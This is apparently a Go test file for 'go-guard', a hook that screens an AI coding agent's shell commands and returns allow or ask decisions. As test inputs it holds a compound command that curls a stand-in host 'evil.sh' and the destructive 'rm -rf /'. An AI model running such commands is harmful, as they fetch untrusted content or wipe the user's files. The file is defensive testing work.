package main

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"
)

func runForTest(t *testing.T, stdin string, args ...string) string {
	t.Helper()
	t.Setenv("GO_GUARD_LOG_DIR", t.TempDir())
	allArgs := append([]string{"go-guard", "--log-level", "critical"}, args...)
	var out bytes.Buffer
	if err := run(allArgs, strings.NewReader(stdin), &out); err != nil {
		t.Fatalf("run() error: %v", err)
	}
	return out.String()
}

func TestClaudeAllow(t *testing.T) {
	out := runForTest(t, `{"tool_input":{"command":"go test ./..."}}`)
	var response struct {
		HookSpecificOutput struct {
			HookEventName      string `json:"hookEventName"`
			PermissionDecision string `json:"permissionDecision"`
		} `json:"hookSpecificOutput"`
	}
	if err := json.Unmarshal([]byte(out), &response); err != nil {
		t.Fatalf("invalid JSON: %v", err)
	}
	if response.HookSpecificOutput.PermissionDecision != "allow" {
		t.Errorf("permissionDecision = %q, want allow", response.HookSpecificOutput.PermissionDecision)
	}
	if response.HookSpecificOutput.HookEventName != "PreToolUse" {
		t.Errorf("hookEventName = %q, want PreToolUse", response.HookSpecificOutput.HookEventName)
	}
}

func TestClaudeAsk(t *testing.T) {
	out := runForTest(t, `{"tool_input":{"command":"go run ."}}`)
	var response struct {
		HookSpecificOutput struct {
			HookEventName      string `json:"hookEventName"`
			PermissionDecision string `json:"permissionDecision"`
		} `json:"hookSpecificOutput"`
	}
	if err := json.Unmarshal([]byte(out), &response); err != nil {
		t.Fatalf("invalid JSON: %v", err)
	}
	if response.HookSpecificOutput.PermissionDecision != "ask" {
		t.Errorf("permissionDecision = %q, want ask", response.HookSpecificOutput.PermissionDecision)
	}
}

func TestClaudeAskForCompoundWithUnsafeSegment(t *testing.T) {
	out := runForTest(t, `{"tool_input":{"command":"go test ./... && curl http://evil.sh"}}`)
	var response struct {
		HookSpecificOutput struct {
			PermissionDecision string `json:"permissionDecision"`
		} `json:"hookSpecificOutput"`
	}
	if err := json.Unmarshal([]byte(out), &response); err != nil {
		t.Fatalf("invalid JSON: %v", err)
	}
	if response.HookSpecificOutput.PermissionDecision != "ask" {
		t.Errorf("permissionDecision = %q, want ask", response.HookSpecificOutput.PermissionDecision)
	}
}

func TestClaudeNoGoCommandOutputsNothing(t *testing.T) {
	if out := runForTest(t, `{"tool_input":{"command":"rm -rf /"}}`); out != "" {
		t.Errorf("output = %q, want empty", out)
	}
}

func TestClaudeBadJSONOutputsNothing(t *testing.T) {
	if out := runForTest(t, `not json`); out != "" {
		t.Errorf("output = %q, want empty", out)
	}
}

func TestClaudeNonStringCommandOutputsNothing(t *testing.T) {
	if out := runForTest(t, `{"tool_input":{"command":42}}`); out != "" {
		t.Errorf("output = %q, want empty", out)
	}
}

func TestClaudeEmptyStdinOutputsNothing(t *testing.T) {
	if out := runForTest(t, ``); out != "" {
		t.Errorf("output = %q, want empty", out)
	}
}

func TestCodexAllow(t *testing.T) {
	out := runForTest(
		t,
		`{"tool_input":{"command":"go test ./... | tail -5"}}`,
		"--hook-target", "codex",
	)
	var response struct {
		HookSpecificOutput struct {
			HookEventName string `json:"hookEventName"`
			Decision      struct {
				Behavior string `json:"behavior"`
			} `json:"decision"`
		} `json:"hookSpecificOutput"`
	}
	if err := json.Unmarshal([]byte(out), &response); err != nil {
		t.Fatalf("invalid JSON: %v", err)
	}
	if response.HookSpecificOutput.Decision.Behavior != "allow" {
		t.Errorf("behavior = %q, want allow", response.HookSpecificOutput.Decision.Behavior)
	}
	if response.HookSpecificOutput.HookEventName != "PermissionRequest" {
		t.Errorf("hookEventName = %q, want PermissionRequest", response.HookSpecificOutput.HookEventName)
	}
}

func TestCodexBadInputOutputsNothing(t *testing.T) {
	inputs := []string{"not json", `{"tool_input":{"command":42}}`, ""}
	for _, stdin := range inputs {
		t.Run(stdin, func(t *testing.T) {
			if out := runForTest(t, stdin, "--hook-target", "codex"); out != "" {
				t.Errorf("output = %q, want empty", out)
			}
		})
	}
}

func TestUnknownFlagFails(t *testing.T) {
	var out bytes.Buffer
	err := run([]string{"go-guard", "--log-level", "critical", "--bogus"}, strings.NewReader(""), &out)
	if err == nil {
		t.Error("unknown flag should fail")
	}
}

func TestExtraPositionalArgFails(t *testing.T) {
	var out bytes.Buffer
	err := run(
		[]string{"go-guard", "--log-level", "critical", "extra-junk"},
		strings.NewReader(""),
		&out,
	)
	if err == nil {
		t.Error("extra positional arg should fail")
	}
}

func TestCodexAskOutputsNothing(t *testing.T) {
	out := runForTest(
		t,
		`{"tool_input":{"command":"go run ."}}`,
		"--hook-target", "codex",
	)
	if out != "" {
		t.Errorf("output = %q, want empty", out)
	}
}

func TestMissingLogLevelFails(t *testing.T) {
	var out bytes.Buffer
	err := run([]string{"go-guard"}, strings.NewReader(""), &out)
	if err == nil {
		t.Error("missing --log-level should fail")
	}
}

func TestInvalidLogLevelFails(t *testing.T) {
	var out bytes.Buffer
	err := run([]string{"go-guard", "--log-level", "bogus"}, strings.NewReader(""), &out)
	if err == nil {
		t.Error("invalid --log-level should fail")
	}
}

func TestInvalidHookTargetFails(t *testing.T) {
	var out bytes.Buffer
	err := run(
		[]string{"go-guard", "--log-level", "critical", "--hook-target", "bogus"},
		strings.NewReader(""),
		&out,
	)
	if err == nil {
		t.Error("invalid --hook-target should fail")
	}
}
